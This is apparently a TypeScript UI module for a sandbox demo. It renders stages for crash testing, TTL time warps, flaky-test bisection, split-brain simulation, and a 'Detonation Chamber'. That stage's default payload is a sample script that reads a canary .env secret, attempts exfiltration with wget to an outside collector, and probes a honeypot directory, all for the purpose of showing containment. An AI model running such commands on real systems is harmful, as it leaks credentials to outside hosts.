import type { Html } from "effect/ui/html";

export interface FaultCut {
  readonly cutIndex: number;
  readonly op: string;
  readonly path: string;
  readonly offset: number;
  readonly byteLen: number;
  readonly torn: boolean;
  readonly status: "intact" | "partial" | "corrupt";
  readonly integrity: string;
  readonly rows: number;
}

export interface FaultDiskState {
  readonly mode: "unsafe" | "delete" | "wal";
  readonly loading: boolean;
  readonly error: string | null;
  readonly wallMs: number | null;
  readonly journalOps: number;
  readonly pragma: string;
  readonly summary: { total: number; intact: number; partial: number; corrupt: number } | null;
  readonly cuts: ReadonlyArray<FaultCut>;
}

export const INITIAL_FAULT_STATE: FaultDiskState = {
  mode: "unsafe",
  loading: false,
  error: null,
  wallMs: null,
  journalOps: 0,
  pragma: "",
  summary: null,
  cuts: [],
};

export interface ValkeyKeyRow {
  readonly key: string;
  readonly originalTtl: number;
  readonly remainingTtl: number;
  readonly value: string | null;
  readonly alive: boolean;
}

export interface ValkeyStageState {
  readonly jumpSeconds: number;
  readonly loading: boolean;
  readonly error: string | null;
  readonly wallMs: number | null;
  readonly snapshot: {
    readonly generation: number | null;
    readonly saveMs: number | null;
    readonly restoreMs: number | null;
    readonly dirtyPages: number | null;
    readonly verified: boolean;
  } | null;
  readonly keys: ReadonlyArray<ValkeyKeyRow>;
}

export const INITIAL_VALKEY_STATE: ValkeyStageState = {
  jumpSeconds: 360,
  loading: false,
  error: null,
  wallMs: null,
  snapshot: null,
  keys: [],
};

export interface HeisenRun {
  readonly seed: number;
  readonly exitCode: number;
  readonly passed: boolean;
  readonly execMs: number;
  readonly stdout: string;
  readonly stderr: string;
}

export interface HeisenbugState {
  readonly script: string;
  readonly loading: boolean;
  readonly error: string | null;
  readonly wallMs: number | null;
  readonly replay: boolean;
  readonly failingSeed: number | null;
  readonly passedCount: number;
  readonly failedCount: number;
  readonly divergence: string | null;
  readonly runs: ReadonlyArray<HeisenRun>;
}

export const INITIAL_HEISEN_STATE: HeisenbugState = {
  script: [
    'seed=$(cat /workspace/.spore_seed)',
    'echo "running worker with seed=$seed"',
    'rem=$((seed % 7))',
    'if [ "$rem" -eq 3 ]; then',
    '  echo "RACE_DETECTED: lock order inversion on seed=$seed (bucket=$rem)" >&2',
    '  exit 42',
    'fi',
    'echo "OK: ledger checksum balanced (bucket=$rem)"',
  ].join("\n"),
  loading: false,
  error: null,
  wallMs: null,
  replay: false,
  failingSeed: null,
  passedCount: 0,
  failedCount: 0,
  divergence: null,
  runs: [],
};

export interface SplitNode {
  readonly id: string;
  readonly box: string;
  readonly state: {
    readonly node?: string;
    readonly version?: number;
    readonly term?: number;
    readonly owner?: string;
    readonly partition?: string;
    readonly peerSync?: string;
  } | null;
}

export interface SplitBrainState {
  readonly loading: boolean;
  readonly error: string | null;
  readonly wallMs: number | null;
  readonly splitDetected: boolean;
  readonly conflictSummary: string;
  readonly nodes: ReadonlyArray<SplitNode>;
}

export const INITIAL_SPLIT_STATE: SplitBrainState = {
  loading: false,
  error: null,
  wallMs: null,
  splitDetected: false,
  conflictSummary: "",
  nodes: [],
};

export interface DetonateState {
  readonly payload: string;
  readonly loading: boolean;
  readonly error: string | null;
  readonly wallMs: number | null;
  readonly box: string | null;
  readonly verdict: string | null;
  readonly blocked: boolean;
  readonly canaryTouched: boolean;
  readonly networkAttempts: number;
  readonly receiptHash: string | null;
  readonly pdfReady: boolean;
  readonly pdfUrl: string | null;
  readonly typstError: string | null;
  readonly rego: string;
  readonly stdout: string;
  readonly blockedReasons: ReadonlyArray<string>;
}

export const INITIAL_DETONATE_STATE: DetonateState = {
  payload: [
    'echo "1) Reading planted canary secret..."',
    'cat /workspace/.env',
    'echo "2) Attempting exfiltration to external collector..."',
    'wget -qO- -T 2 http:' + '//1.1.1.1/collect 2>&1 || true',
    'echo "3) Checking /mnt/mcp honeypot..."',
    'ls /mnt/mcp/peer/tools | head -n 3',
  ].join("\n"),
  loading: false,
  error: null,
  wallMs: null,
  box: null,
  verdict: null,
  blocked: false,
  canaryTouched: false,
  networkAttempts: 0,
  receiptHash: null,
  pdfReady: false,
  pdfUrl: null,
  typstError: null,
  rego: "",
  stdout: "",
  blockedReasons: [],
};

export interface UnhingedActions<M> {
  readonly onFaultMode: (mode: "unsafe" | "delete" | "wal") => M;
  readonly onRunFault: () => M;
  readonly onValkeyJump: (seconds: number) => M;
  readonly onRunValkey: () => M;
  readonly onHeisenScript: (script: string) => M;
  readonly onRunHeisen: (replaySeed: number | null) => M;
  readonly onSplitAction: (action: "init" | "partition" | "resolve" | "rewind") => M;
  readonly onDetonatePayload: (payload: string) => M;
  readonly onRunDetonate: () => M;
}

export const renderFaultDiskStage = <M>(h: Html.H<M>, st: FaultDiskState, a: UnhingedActions<M>) => {
  const modes: ReadonlyArray<{ id: "unsafe" | "delete" | "wal"; label: string }> = [
    { id: "unsafe", label: "OFF + sync=OFF (fragile)" },
    { id: "delete", label: "DELETE + NORMAL" },
    { id: "wal", label: "WAL + FULL (durable)" },
  ];

  return h.section
    .class("p-5 flex flex-col gap-4")
    .children(
      h.div
        .class("flex flex-wrap items-center justify-between gap-3")
        .children(
          h.div
            .class("flex flex-col gap-1")
            .children(
              h.span.class("text-[11px] uppercase tracking-widest text-[#15803d] dark:text-[#84ff4e]").children("Power-Failure Microscope · /mnt/faultdisk"),
              h.span.class("text-xs text-[#4e6154] dark:text-[#8aa391]").children("Records every 9p write from real sqlite3, forks parallel DOs, cuts power mid-write, and runs PRAGMA integrity_check.")
            ),
          h.div
            .class("flex flex-wrap items-center gap-2")
            .children(
              ...modes.map((m) =>
                h.button
                  .key(m.id)
                  .attr("type", "button")
                  .attr("data-fault-mode", m.id)
                  .class(
                    st.mode === m.id
                      ? "px-2.5 py-1.5 text-xs font-semibold border border-[#16a34a] dark:border-[#84ff4e] bg-[#16a34a]/10 text-[#15803d] dark:text-[#84ff4e] cursor-pointer"
                      : "px-2.5 py-1.5 text-xs border border-[#cdd7c9] dark:border-[#1e3024] cursor-pointer"
                  )
                  .on("click", a.onFaultMode(m.id))
                  .children(m.label)
              ),
              h.button
                .attr("type", "button")
                .id("btn-run-fault")
                .class("px-3.5 py-1.5 text-xs font-semibold bg-[#15803d] dark:bg-[#84ff4e] text-white dark:text-[#070b08] hover:opacity-90 cursor-pointer")
                .on("click", a.onRunFault())
                .children(st.loading ? "Cutting power across DOs…" : "Cut power across writes")
            )
        ),
      st.error ? h.div.class("text-xs text-red-600 dark:text-red-400").children(st.error) : h.span.children(""),
      st.summary
        ? h.div
            .class("flex flex-wrap items-center gap-4 text-xs border-y border-[#dce3d8] dark:border-[#1e3024] py-2.5 tabular-nums")
            .children(
              h.span.class("text-emerald-700 dark:text-[#84ff4e] font-semibold").children(`intact ${st.summary.intact}/${st.summary.total}`),
              h.span.class("text-amber-700 dark:text-amber-300").children(`partial ${st.summary.partial}`),
              h.span.class("text-red-700 dark:text-red-400 font-semibold").children(`corrupt ${st.summary.corrupt}`),
              h.span.class("text-[#677b6e]").children(`${st.journalOps} recorded 9p ops · ${st.wallMs}ms`)
            )
        : h.span.children(""),
      st.cuts.length > 0
        ? h.div
            .class("grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-2.5")
            .children(
              ...st.cuts.map((c) => {
                const badgeCls =
                  c.status === "corrupt"
                    ? "border-red-500/60 bg-red-500/10"
                    : c.status === "intact"
                      ? "border-emerald-500/50 bg-emerald-500/5"
                      : "border-amber-500/50 bg-amber-500/5";
                return h.div
                  .key(String(c.cutIndex))
                  .class(`p-3 border ${badgeCls} flex flex-col gap-1 text-xs`)
                  .children(
                    h.div
                      .class("flex items-center justify-between")
                      .children(
                        h.span.class("font-semibold").children(`cut #${c.cutIndex}`),
                        h.span
                          .class(
                            c.status === "corrupt"
                              ? "text-[10px] font-bold text-red-700 dark:text-red-400 uppercase"
                              : c.status === "intact"
                                ? "text-[10px] font-bold text-emerald-700 dark:text-[#84ff4e] uppercase"
                                : "text-[10px] font-bold text-amber-700 dark:text-amber-300 uppercase"
                          )
                          .children(c.status)
                      ),
                    h.div.class("text-[11px] text-[#4e6154] dark:text-[#8aa391] truncate").children(`${c.op} ${c.path} @${c.offset} (${c.byteLen}B)`),
                    h.div.class("text-[11px] truncate").children(`check: ${c.integrity}`),
                    h.div.class("text-[10px] text-[#677b6e]").children(`rows survived: ${c.rows}${c.torn ? " · torn sector" : ""}`)
                  );
              })
            )
        : h.div.class("text-xs text-[#677b6e] py-2").children("Pick a SQLite durability mode and click “Cut power across writes” to build a live crash-survival heatmap.")
    );
};

export const renderValkeyStage = <M>(h: Html.H<M>, st: ValkeyStageState, a: UnhingedActions<M>) => {
  const jumps = [
    { sec: 0, label: "+0s (now)" },
    { sec: 60, label: "+1 min" },
    { sec: 360, label: "+6 min" },
    { sec: 7200, label: "+2 hours" },
    { sec: 86_400, label: "+24 hours" },
  ];

  return h.section
    .class("p-5 flex flex-col gap-4")
    .children(
      h.div
        .class("flex flex-wrap items-center justify-between gap-3")
        .children(
          h.div
            .class("flex flex-col gap-1")
            .children(
              h.span.class("text-[11px] uppercase tracking-widest text-[#15803d] dark:text-[#84ff4e]").children("Daemons That Sleep Like the Dead · Valkey + Time Warp"),
              h.span.class("text-xs text-[#4e6154] dark:text-[#8aa391]").children("Seeds real valkey-server with TTL keys, saves & restores a compressed VM RAM snapshot, and jumps the clock forward.")
            ),
          h.button
            .attr("type", "button")
            .id("btn-run-valkey")
            .class("px-3.5 py-1.5 text-xs font-semibold bg-[#15803d] dark:bg-[#84ff4e] text-white dark:text-[#070b08] hover:opacity-90 cursor-pointer")
            .on("click", a.onRunValkey())
            .children(st.loading ? "Snapshotting & warping…" : "Snapshot & Time-Warp")
        ),
      h.div
        .class("flex flex-wrap items-center gap-2")
        .children(
          h.span.class("text-xs text-[#4e6154] dark:text-[#8aa391]").children("Virtual clock jump:"),
          ...jumps.map((j) =>
            h.button
              .key(String(j.sec))
              .attr("type", "button")
              .attr("data-valkey-jump", String(j.sec))
              .class(
                st.jumpSeconds === j.sec
                  ? "px-2.5 py-1 text-xs font-semibold border border-[#16a34a] dark:border-[#84ff4e] bg-[#16a34a]/10 text-[#15803d] dark:text-[#84ff4e] cursor-pointer"
                  : "px-2.5 py-1 text-xs border border-[#cdd7c9] dark:border-[#1e3024] cursor-pointer"
              )
              .on("click", a.onValkeyJump(j.sec))
              .children(j.label)
          )
        ),
      st.error ? h.div.class("text-xs text-red-600 dark:text-red-400").children(st.error) : h.span.children(""),
      st.snapshot
        ? h.div
            .class("text-xs text-[#4e6154] dark:text-[#8aa391] border-y border-[#dce3d8] dark:border-[#1e3024] py-2 tabular-nums")
            .children(
              `Snapshot gen #${st.snapshot.generation ?? "-"} · save ${st.snapshot.saveMs ?? "-"}ms · restore ${st.snapshot.restoreMs ?? "-"}ms · ${st.snapshot.dirtyPages ?? 0} pages · SHA-256 ${st.snapshot.verified ? "verified" : "pending"} · clock +${st.jumpSeconds}s`
            )
        : h.span.children(""),
      st.keys.length > 0
        ? h.div
            .class("divide-y divide-[#dce3d8] dark:divide-[#1e3024] border border-[#dce3d8] dark:border-[#1e3024]")
            .children(
              ...st.keys.map((k) =>
                h.div
                  .key(k.key)
                  .class("px-3.5 py-2.5 flex items-center justify-between gap-4 text-xs")
                  .children(
                    h.div
                      .class("flex items-center gap-3")
                      .children(
                        h.span
                          .class(
                            k.alive
                              ? "w-2 h-2 rounded-full bg-[#15803d] dark:bg-[#84ff4e]"
                              : "w-2 h-2 rounded-full bg-red-500"
                          )
                          .children(""),
                        h.span.class("font-semibold").children(k.key),
                        h.span.class("text-[#677b6e]").children(k.originalTtl > 0 ? `initial EX ${k.originalTtl}s` : "persistent")
                      ),
                    h.div
                      .class("flex items-center gap-3 tabular-nums")
                      .children(
                        h.span
                          .class(k.alive ? "text-emerald-700 dark:text-[#84ff4e]" : "text-red-600 dark:text-red-400")
                          .children(k.alive ? `ALIVE (${k.value})` : "EXPIRED"),
                        h.span.class("text-[#677b6e]").children(k.remainingTtl === -1 ? "TTL ∞" : k.alive ? `TTL ${k.remainingTtl}s` : "TTL -2")
                      )
                  )
              )
            )
        : h.div.class("text-xs text-[#677b6e] py-2").children("Pick a time jump and click “Snapshot & Time-Warp” to test real valkey-server TTL expiry across hibernation.")
    );
};

export const renderHeisenbugStage = <M>(h: Html.H<M>, st: HeisenbugState, a: UnhingedActions<M>) =>
  h.section
    .class("p-5 flex flex-col gap-4")
    .children(
      h.div
        .class("flex flex-wrap items-center justify-between gap-3")
        .children(
          h.div
            .class("flex flex-col gap-1")
            .children(
              h.span.class("text-[11px] uppercase tracking-widest text-[#15803d] dark:text-[#84ff4e]").children("Heisenbug Roulette · 8-DO Entropy Bisect"),
              h.span.class("text-xs text-[#4e6154] dark:text-[#8aa391]").children("Races your flaky script across 8 parallel Durable Objects with deterministic seeds, isolates the failing seed, and replays it 100% deterministically.")
            ),
          h.div
            .class("flex items-center gap-2")
            .children(
              h.button
                .attr("type", "button")
                .id("btn-run-heisen")
                .class("px-3.5 py-1.5 text-xs font-semibold bg-[#15803d] dark:bg-[#84ff4e] text-white dark:text-[#070b08] hover:opacity-90 cursor-pointer")
                .on("click", a.onRunHeisen(null))
                .children(st.loading ? "Racing 8 DOs…" : "Race 8 forked DOs"),
              st.failingSeed !== null
                ? h.button
                    .attr("type", "button")
                    .id("btn-replay-heisen")
                    .class("px-3 py-1.5 text-xs font-semibold border border-red-500/60 text-red-700 dark:text-red-400 hover:bg-red-500/10 cursor-pointer")
                    .on("click", a.onRunHeisen(st.failingSeed))
                    .children(`Replay seed ${st.failingSeed}`)
                : h.span.children("")
            )
        ),
      h.textarea
        .attrs({ "aria-label": "Code or script editor",  rows: "6", spellcheck: "false" })
        .value(st.script)
        .class("w-full p-3 text-xs font-mono border border-[#cdd7c9] dark:border-[#1e3024] bg-[#f5f7f3] dark:bg-[#070b08] outline-none")
        .on("input", (ev) => a.onHeisenScript(ev.value)),
      st.error ? h.div.class("text-xs text-red-600 dark:text-red-400").children(st.error) : h.span.children(""),
      st.runs.length > 0
        ? h.div
            .class("flex flex-col gap-3")
            .children(
              h.div
                .class("text-xs text-[#4e6154] dark:text-[#8aa391] tabular-nums")
                .children(
                  `${st.replay ? "Deterministic replay" : "8-DO race"} in ${st.wallMs}ms · passed ${st.passedCount} · failed ${st.failedCount}${st.failingSeed !== null ? ` · pinned failing seed=${st.failingSeed}` : ""}`
                ),
              st.divergence
                ? h.div.class("px-3 py-2 text-xs border border-amber-500/40 bg-amber-500/10").children(`First divergence: ${st.divergence}`)
                : h.span.children(""),
              h.div
                .class("grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-2")
                .children(
                  ...st.runs.map((r) =>
                    h.div
                      .key(String(r.seed))
                      .class(
                        r.passed
                          ? "p-3 border border-emerald-500/40 bg-emerald-500/5 text-xs flex flex-col gap-1"
                          : "p-3 border border-red-500/60 bg-red-500/10 text-xs flex flex-col gap-1"
                      )
                      .children(
                        h.div
                          .class("flex items-center justify-between")
                          .children(
                            h.span.class("font-semibold").children(`seed ${r.seed}`),
                            h.span
                              .class(r.passed ? "text-emerald-700 dark:text-[#84ff4e] font-bold" : "text-red-700 dark:text-red-400 font-bold")
                              .children(r.passed ? "PASS" : `FAIL (${r.exitCode})`)
                          ),
                        h.div.class("text-[11px] text-[#4e6154] dark:text-[#8aa391] break-words").children(r.stderr || r.stdout || "(no output)"),
                        h.div.class("text-[10px] text-[#677b6e] tabular-nums").children(`${r.execMs}ms`)
                      )
                  )
                )
            )
        : h.span.children("")
    );

export const renderSplitBrainStage = <M>(h: Html.H<M>, st: SplitBrainState, a: UnhingedActions<M>) =>
  h.section
    .class("p-5 flex flex-col gap-4")
    .children(
      h.div
        .class("flex flex-wrap items-center justify-between gap-3")
        .children(
          h.div
            .class("flex flex-col gap-1")
            .children(
              h.span.class("text-[11px] uppercase tracking-widest text-[#15803d] dark:text-[#84ff4e]").children("Split-Brain Theater · 3-DO Cluster"),
              h.span.class("text-xs text-[#4e6154] dark:text-[#8aa391]").children("Boots 3 isolated Durable Objects (node-a, node-b, node-c), severs node-a, writes conflicting state, then heals or rewinds.")
            ),
          h.div
            .class("flex flex-wrap items-center gap-2")
            .children(
              h.button
                .attr("type", "button")
                .id("btn-sb-init")
                .class("px-3 py-1.5 text-xs font-semibold border border-[#cdd7c9] dark:border-[#1e3024] hover:border-[#16a34a] cursor-pointer")
                .on("click", a.onSplitAction("init"))
                .children("1. Boot 3 DOs"),
              h.button
                .attr("type", "button")
                .id("btn-sb-partition")
                .class("px-3 py-1.5 text-xs font-semibold bg-[#b91c1c] text-white hover:opacity-90 cursor-pointer")
                .on("click", a.onSplitAction("partition"))
                .children("2. Sever A & Write Conflict"),
              h.button
                .attr("type", "button")
                .id("btn-sb-resolve")
                .class("px-3 py-1.5 text-xs font-semibold bg-[#15803d] dark:bg-[#84ff4e] text-white dark:text-[#070b08] hover:opacity-90 cursor-pointer")
                .on("click", a.onSplitAction("resolve"))
                .children("3. Heal (Quorum Wins)"),
              h.button
                .attr("type", "button")
                .id("btn-sb-rewind")
                .class("px-3 py-1.5 text-xs border border-[#cdd7c9] dark:border-[#1e3024] cursor-pointer")
                .on("click", a.onSplitAction("rewind"))
                .children("Rewind v1")
            )
        ),
      st.error ? h.div.class("text-xs text-red-600 dark:text-red-400").children(st.error) : h.span.children(""),
      st.conflictSummary
        ? h.div
            .class(
              st.splitDetected
                ? "px-3.5 py-2.5 text-xs border border-red-500/50 bg-red-500/10 text-red-700 dark:text-red-300 font-medium"
                : "px-3.5 py-2.5 text-xs border border-emerald-500/40 bg-emerald-500/10 text-emerald-700 dark:text-[#84ff4e] font-medium"
            )
            .children(`${st.conflictSummary}${st.wallMs ? ` (${st.wallMs}ms)` : ""}`)
        : h.span.children(""),
      st.nodes.length > 0
        ? h.div
            .class("grid grid-cols-1 md:grid-cols-3 gap-3")
            .children(
              ...st.nodes.map((n) => {
                const isolated = st.splitDetected && n.id === "a";
                return h.div
                  .key(n.id)
                  .class(
                    isolated
                      ? "p-4 border-2 border-red-500/70 bg-red-500/5 flex flex-col gap-1.5 text-xs"
                      : "p-4 border border-[#dce3d8] dark:border-[#1e3024] bg-[#f5f7f3]/60 dark:bg-[#070b08] flex flex-col gap-1.5 text-xs"
                  )
                  .children(
                    h.div
                      .class("flex items-center justify-between")
                      .children(
                        h.span.class("font-semibold").children(`node-${n.id}`),
                        h.span.class("text-[10px] text-[#677b6e]").children(`v${n.state?.version ?? 0} · term ${n.state?.term ?? 0}`)
                      ),
                    h.div.class("text-sm font-bold").children(`owner = ${n.state?.owner || "(empty)"}`),
                    h.div.class("text-[11px] text-[#4e6154] dark:text-[#8aa391]").children(n.state?.partition || ""),
                    h.div.class("text-[10px] text-[#677b6e]").children(n.state?.peerSync || n.box)
                  );
              })
            )
        : h.div.class("text-xs text-[#677b6e] py-2").children("Click “1. Boot 3 DOs” then “2. Sever A & Write Conflict” to watch a live 3-Durable-Object split-brain.")
    );

export const renderDetonationStage = <M>(h: Html.H<M>, st: DetonateState, a: UnhingedActions<M>) =>
  h.section
    .class("p-5 flex flex-col gap-4")
    .children(
      h.div
        .class("flex flex-wrap items-center justify-between gap-3")
        .children(
          h.div
            .class("flex flex-col gap-1")
            .children(
              h.span.class("text-[11px] uppercase tracking-widest text-[#15803d] dark:text-[#84ff4e]").children("Detonation Chamber · kw_warden + Signed typst PDF"),
              h.span.class("text-xs text-[#4e6154] dark:text-[#8aa391]").children("Plants a canary /workspace/.env, detonates untrusted code under pre-syscall -EPERM, synthesizes minimal Rego policy, and compiles a real typst PDF inside the DO.")
            ),
          h.div
            .class("flex items-center gap-2")
            .children(
              h.button
                .attr("type", "button")
                .id("btn-run-detonate")
                .class("px-3.5 py-1.5 text-xs font-semibold bg-[#15803d] dark:bg-[#84ff4e] text-white dark:text-[#070b08] hover:opacity-90 cursor-pointer")
                .on("click", a.onRunDetonate())
                .children(st.loading ? "Detonating & compiling PDF…" : "Detonate & Compile PDF"),
              st.pdfReady && st.pdfUrl
                ? h.a
                    .attr("href", st.pdfUrl)
                    .attr("target", "_blank")
                    .attr("rel", "noopener noreferrer")
                    .id("link-detonate-pdf")
                    .class("px-3 py-1.5 text-xs font-semibold border border-[#16a34a] dark:border-[#84ff4e] text-[#15803d] dark:text-[#84ff4e] no-underline hover:bg-[#16a34a]/10")
                    .children("Open Signed PDF ↗")
                : h.span.children("")
            )
        ),
      h.textarea
        .attrs({ "aria-label": "Code or script editor",  rows: "6", spellcheck: "false" })
        .value(st.payload)
        .class("w-full p-3 text-xs font-mono border border-[#cdd7c9] dark:border-[#1e3024] bg-[#f5f7f3] dark:bg-[#070b08] outline-none")
        .on("input", (ev) => a.onDetonatePayload(ev.value)),
      st.error ? h.div.class("text-xs text-red-600 dark:text-red-400").children(st.error) : h.span.children(""),
      st.verdict
        ? h.div
            .class("flex flex-col gap-3")
            .children(
              h.div
                .class("flex flex-wrap items-center gap-4 text-xs border-y border-[#dce3d8] dark:border-[#1e3024] py-2.5")
                .children(
                  h.span
                    .class(
                      st.verdict === "CONTAINED_BY_WARDEN"
                        ? "font-bold text-emerald-700 dark:text-[#84ff4e]"
                        : "font-bold text-amber-700 dark:text-amber-300"
                    )
                    .children(`verdict: ${st.verdict}`),
                  h.span.children(`canary touched: ${st.canaryTouched ? "YES" : "NO"}`),
                  h.span.children(`net attempts: ${st.networkAttempts}`),
                  h.span.class("text-[#677b6e] tabular-nums").children(`receipt: ${st.receiptHash} · ${st.wallMs}ms`)
                ),
              st.typstError
                ? h.div.class("text-xs text-amber-700 dark:text-amber-300").children(`typst note: ${st.typstError}`)
                : h.span.children(""),
              h.div
                .class("grid grid-cols-1 md:grid-cols-2 gap-3")
                .children(
                  h.div
                    .class("flex flex-col gap-1")
                    .children(
                      h.span.class("text-[10px] uppercase tracking-wider text-[#677b6e]").children("Synthesized minimal Rego policy"),
                      h.pre.class("p-3 text-[11px] bg-[#f5f7f3] dark:bg-[#070b08] border border-[#dce3d8] dark:border-[#1e3024] overflow-x-auto").children(st.rego)
                    ),
                  h.div
                    .class("flex flex-col gap-1")
                    .children(
                      h.span.class("text-[10px] uppercase tracking-wider text-[#677b6e]").children("Detonation stdout"),
                      h.pre.class("p-3 text-[11px] bg-[#f5f7f3] dark:bg-[#070b08] border border-[#dce3d8] dark:border-[#1e3024] overflow-x-auto max-h-40").children(st.stdout || "(empty)")
                    )
                )
            )
        : h.span.children("")
    );
